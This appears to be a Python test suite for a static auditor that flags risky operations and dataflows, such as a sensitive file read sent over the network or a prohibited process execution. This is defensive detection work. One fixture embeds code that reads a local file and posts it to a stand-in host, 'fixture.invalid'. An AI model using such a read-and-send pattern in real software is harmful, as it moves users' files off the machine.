from __future__ import annotations

import copy
import json
import sys
import tempfile
import unittest
from pathlib import Path

import pyarrow as pa
import pyarrow.parquet as pq

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from auditor.graph.mg1_ast import build_mg1_graph
from auditor.graph.mg2_builder import build_mg2a_operations
from auditor.graph.mg2_integration import build_mg2_integration
from auditor.graph.mg2b_builder import build_mg2b_dataflow
from auditor.graph.mg2c_builder import build_mg2c_assessments
from auditor.graph.mg3_builder import build_mg3_candidates
from auditor.graph.mg3_candidates import generate_candidates
from auditor.graph.mg3_contracts import CandidateType
from auditor.graph.mg3_validation import _load_mg2_tables, validate_candidate_rows, validate_mg3_directory
from auditor.graph.p1_adapter import sha256_file
from tests.test_graph_mg1 import create_fixture


POLICY_PATH = Path(__file__).parent / "fixtures" / "policies" / "offline_converter.json"


def operation(
    operation_id: str, operation_type: str, *, case_id: str = "case_1",
    line: int = 1, analysis_status: str = "STATICALLY_RESOLVED",
) -> dict[str, object]:
    return {
        "operation_id": operation_id, "case_id": case_id, "relative_path": "main.py",
        "ast_entity_id": f"ast-{operation_id}", "operation_type": operation_type,
        "callee_symbol": "fixture.call", "resolved_api_symbol": "fixture.call",
        "resolution_status": "RESOLVED", "line_start": line, "line_end": line,
        "column_start": 0, "column_end": 10,
        "argument_summary": "{}", "evidence_ref": f"fixture:main.py:L{line}-L{line}",
        "catalog_version": "mg2a_python_api_catalog_v1", "analysis_status": analysis_status,
    }


def flow(
    flow_id: str, source: str = "source", sink: str = "sink", *,
    case_id: str = "case_1", status: str = "STATICALLY_SUPPORTED",
) -> dict[str, object]:
    return {
        "flow_id": flow_id, "case_id": case_id, "source_operation_id": source,
        "sink_operation_id": sink, "flow_status": status, "flow_kind": "LOCAL_DEF_USE",
        "supporting_ast_entity_ids": "[]", "supporting_evidence_refs": "[]",
        "source_span": "{}", "sink_span": "{}", "analysis_method": "fixture",
        "limitations": "[]", "schema_version": "mg2b_dataflow_v1",
    }


def assessment(
    assessment_id: str, operation_id: str, operation_type: str, *,
    case_id: str = "case_1", state: str = "PERMITTED",
) -> dict[str, object]:
    no_policy = state == "UNRESOLVED"
    return {
        "assessment_id": assessment_id, "case_id": case_id, "operation_id": operation_id,
        "task_id": None if no_policy else "task", "policy_id": None if no_policy else "policy",
        "policy_version": None if no_policy else "1", "assessment_state": state,
        "operation_type": operation_type, "normalized_target": None,
        "target_status": "NOT_EVALUATED" if no_policy else "RESOLVED",
        "matched_rule_refs": "[]" if no_policy else '["default_action"]',
        "decision_reason": "trusted_policy_not_provided" if no_policy else "fixture_decision",
        "evidence_refs": "[]", "analysis_method": "fixture", "limitations": "[]",
        "schema_version": "mg2c_assessment_v1",
    }


class MG3CandidateRuleTests(unittest.TestCase):
    def test_deterministic_ids_and_semantic_deduplication(self) -> None:
        operations = [operation("source", "FILE_READ"), operation("sink", "NETWORK_SEND", line=2)]
        flows = [flow("flow-a"), flow("flow-b")]
        first = generate_candidates(operations, flows, [])
        second = generate_candidates(operations, flows, [])
        self.assertEqual(first[:2], second[:2])
        self.assertEqual(len(first[0]), 1)
        self.assertEqual(first[0][0]["candidate_type"], CandidateType.SENSITIVE_READ_TO_NETWORK_CANDIDATE.value)
        self.assertEqual(len(first[1]), 4)

    def test_cooccurrence_without_flow_creates_no_dataflow_candidate(self) -> None:
        operations = [operation("source", "FILE_READ"), operation("sink", "NETWORK_SEND", line=2)]
        candidates, evidence, _ = generate_candidates(operations, [], [])
        self.assertEqual(candidates, [])
        self.assertEqual(evidence, [])

    def test_missing_endpoint_and_unsupported_flow_are_explicit(self) -> None:
        operations = [operation("source", "FILE_READ")]
        candidates, _, counters = generate_candidates(
            operations,
            [flow("missing", sink="absent"), flow("unsupported", sink="absent", status="UNSUPPORTED")],
            [],
        )
        self.assertEqual(candidates, [])
        self.assertEqual(counters["case_1"]["missing_flow_endpoint_count"], 1)
        self.assertEqual(counters["case_1"]["unsupported_flow_status_count"], 1)

    def test_policy_conflict_is_unreviewed_not_malicious_ground_truth(self) -> None:
        operations = [operation("sink", "PROCESS_EXEC")]
        candidates, evidence, _ = generate_candidates(
            operations, [], [assessment("assessment", "sink", "PROCESS_EXEC", state="PROHIBITED")]
        )
        self.assertEqual(candidates[0]["candidate_type"], CandidateType.POLICY_CONFLICT_CANDIDATE.value)
        self.assertEqual(candidates[0]["candidate_status"], "UNREVIEWED")
        self.assertIn("policy_conflict_is_not_malicious_intent", candidates[0]["uncertainty_reasons"])
        self.assertEqual(validate_candidate_rows(candidates, evidence, operations, [], [assessment("assessment", "sink", "PROCESS_EXEC", state="PROHIBITED")])["status"], "valid")

    def test_unresolved_high_impact_operation_requires_review(self) -> None:
        operations = [operation("sink", "DYNAMIC_EXEC")]
        assessments = [assessment("assessment", "sink", "DYNAMIC_EXEC", state="UNRESOLVED")]
        candidates, _, _ = generate_candidates(operations, [], assessments)
        self.assertEqual(len(candidates), 1)
        self.assertEqual(candidates[0]["candidate_type"], CandidateType.UNRESOLVED_HIGH_IMPACT_OPERATION.value)
        self.assertEqual(candidates[0]["analysis_status"], "UNRESOLVED")

    def test_validator_rejects_cross_case_duplicate_and_leakage(self) -> None:
        operations = [operation("source", "FILE_READ"), operation("sink", "NETWORK_SEND", line=2)]
        flows = [flow("flow-a")]
        candidates, evidence, _ = generate_candidates(operations, flows, [])
        duplicate_report = validate_candidate_rows(candidates + [copy.deepcopy(candidates[0])], evidence, operations, flows, [])
        self.assertEqual(duplicate_report["status"], "invalid")
        duplicate_evidence_report = validate_candidate_rows(candidates, evidence + [copy.deepcopy(evidence[0])], operations, flows, [])
        self.assertEqual(duplicate_evidence_report["status"], "invalid")
        cross_case = copy.deepcopy(candidates)
        cross_case[0]["case_id"] = "case_2"
        self.assertEqual(validate_candidate_rows(cross_case, evidence, operations, flows, [])["status"], "invalid")
        leaked = copy.deepcopy(candidates)
        leaked[0]["uncertainty_reasons"] = '[{"judgment":"fixture"}]'
        self.assertGreater(validate_candidate_rows(leaked, evidence, operations, flows, [])["forbidden_field_occurrence_count"], 0)

    def test_unsupported_operation_type_is_counted_not_promoted(self) -> None:
        candidates, _, counters = generate_candidates([operation("other", "OTHER")], [], [])
        self.assertEqual(candidates, [])
        self.assertEqual(counters["case_1"]["unsupported_operation_type_count"], 1)

    def test_malformed_input_schema_is_rejected(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            path = Path(temporary) / "malformed.parquet"
            pq.write_table(pa.table({"operation_id": ["only-one-field"]}), path)
            artifact = {
                "path": str(path), "sha256": sha256_file(path),
                "size_bytes": path.stat().st_size, "row_count": 1,
            }
            contract = {
                "tables": {
                    "operations": artifact,
                    "dataflow_candidates": artifact,
                    "policy_assessments": artifact,
                }
            }
            with self.assertRaisesRegex(ValueError, "input table schema mismatch"):
                _load_mg2_tables(contract)


class MG3BuilderTests(unittest.TestCase):
    def _build_mg2(self, root: Path) -> Path:
        source = (
            "from pathlib import Path\n"
            "import requests\n"
            "data = Path('/workspace/input/a.txt').read_text()\n"
            "requests.post('https://fixture.invalid', data=data)\n"
        )
        p1_dir, archive_path, mg0_dir = create_fixture(
            root, {("case_1", "main.py"): source, ("case_2", "SKILL.md"): "No code.\n"}
        )
        protected = root / "protected"
        mg1 = root / "mg1"
        build_mg1_graph(mg0_dir=mg0_dir, p1_dir=p1_dir, archive_path=archive_path, output_dir=mg1, protected_dataset_root=protected)
        mg2a = root / "mg2a"
        build_mg2a_operations(mg1_dir=mg1, p1_dir=p1_dir, archive_path=archive_path, output_dir=mg2a, protected_dataset_root=protected)
        mg2b = root / "mg2b"
        build_mg2b_dataflow(mg2a_dir=mg2a, p1_dir=p1_dir, archive_path=archive_path, output_dir=mg2b, protected_dataset_root=protected)
        mg2c = root / "mg2c"
        build_mg2c_assessments(mg2a_dir=mg2a, mg2b_dir=mg2b, policy_file=POLICY_PATH, output_dir=mg2c, protected_dataset_root=protected)
        integration = root / "integration"
        build_mg2_integration(mg1_dir=mg1, mg2a_dir=mg2a, mg2b_dir=mg2b, mg2c_dir=mg2c, policy_file=POLICY_PATH, output_dir=integration, protected_dataset_root=protected)
        return integration

    def test_end_to_end_idempotence_evidence_and_schema_rejection(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            integration = self._build_mg2(root)
            first, second = root / "mg3-first", root / "mg3-second"
            first_result = build_mg3_candidates(mg2_integration_dir=integration, output_dir=first, policy_file=POLICY_PATH, protected_dataset_root=root / "protected")
            second_result = build_mg3_candidates(mg2_integration_dir=integration, output_dir=second, policy_file=POLICY_PATH, protected_dataset_root=root / "protected")
            self.assertEqual(first_result["candidate_count"], 2)
            self.assertEqual(validate_mg3_directory(first, policy_file=POLICY_PATH)["status"], "valid")
            for name in ("risk_edge_candidates.parquet", "candidate_evidence.parquet", "candidate_coverage.csv"):
                self.assertEqual(sha256_file(first / name), sha256_file(second / name))
            candidates = pq.read_table(first / "risk_edge_candidates.parquet").to_pylist()
            evidence = pq.read_table(first / "candidate_evidence.parquet").to_pylist()
            self.assertTrue(all(json.loads(row["supporting_evidence_ids"]) for row in candidates))
            self.assertTrue(all(row["evidence_ref"] for row in evidence))
            pq.write_table(pa.table({"candidate_id": ["malformed"]}), first / "risk_edge_candidates.parquet")
            with self.assertRaisesRegex(ValueError, "schema mismatch"):
                validate_mg3_directory(first, policy_file=POLICY_PATH)


if __name__ == "__main__":
    unittest.main()
